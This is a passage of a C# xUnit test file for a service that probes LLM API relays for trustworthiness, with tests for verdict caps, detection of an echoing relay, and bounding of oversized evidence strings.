        Assert.Equal(RelayProbeService.VerdictHighRisk,
            RelayProbeService.ApplyVerdictCaps(RelayProbeService.VerdictHighRisk, allPass));
        Assert.Equal(RelayProbeService.VerdictOffline,
            RelayProbeService.ApplyVerdictCaps(RelayProbeService.VerdictOffline, allPass));
        Assert.Equal(RelayProbeService.VerdictUnknown,
            RelayProbeService.ApplyVerdictCaps(RelayProbeService.VerdictUnknown, allPass));
    }




    [Fact]
    public async Task ProbeAsync_EchoingRelay_IsNotTrusted()
    {
        var handler = new StubHandler(req =>
        {
            if (req.Method != HttpMethod.Post) return new HttpResponseMessage(HttpStatusCode.NotFound) { Content = new StringContent("{}") };
            var prompt = ExtractPrompt(req);
            return new HttpResponseMessage(HttpStatusCode.OK) { Content = new StringContent(ChatJson(prompt), Encoding.UTF8, "application/json") };
        });

        var report = await RelayProbeService.ProbeAsync("https://api.test.com", "sk-test", "gpt-4o", handler: handler);

        Assert.True(report.Reachable);
        Assert.NotEqual("trusted", report.Verdict);
        Assert.NotEqual("mostly-trusted", report.Verdict);
        foreach (var key in new[] { "format", "truncation", "poisoning" })
            Assert.Equal("echoed", report.Probes.First(p => p.Key == key).Summary);
    }



    [Fact]
    public void ClampEvidence_CapsAtTheBound()
    {
        var huge = new string('x', 32 * 1024 * 1024);
        var clamped = RelayProbeService.ClampEvidence(huge);
        Assert.Equal(RelayProbeService.MaxEvidenceChars + 1, clamped.Length);
        Assert.EndsWith("…", clamped);
        Assert.Equal("", RelayProbeService.ClampEvidence(null));
        Assert.Equal("short", RelayProbeService.ClampEvidence("short"));
    }

    [Fact]
    public async Task ProbeAsync_HugeReplies_KeepEveryEvidenceBounded()
    {
        var huge = new string('x', 200_000);
        var handler = new StubHandler(req =>
        {
            if (req.Method != HttpMethod.Post) return new HttpResponseMessage(HttpStatusCode.NotFound) { Content = new StringContent("{}") };
            var prompt = ExtractPrompt(req);
            var content = prompt.Contains("strawberry") ? "3"
                : prompt.Contains("9.11") ? "9.9"
                : prompt.Contains("24 * 7") ? "173"
                : huge;
            return new HttpResponseMessage(HttpStatusCode.OK) { Content = new StringContent(ChatJson(content), Encoding.UTF8, "application/json") };
        });

        var report = await RelayProbeService.ProbeAsync("https://api.test.com", "sk-test", "gpt-4o", handler: handler, dataSet: FiveQuestionDataSet());

        Assert.True(report.Reachable);
        Assert.All(report.Probes, p => Assert.True(p.Evidence.Length <= RelayProbeService.MaxEvidenceChars + 1,
            $"{p.Key} evidence was {p.Evidence.Length} chars"));
    }
}
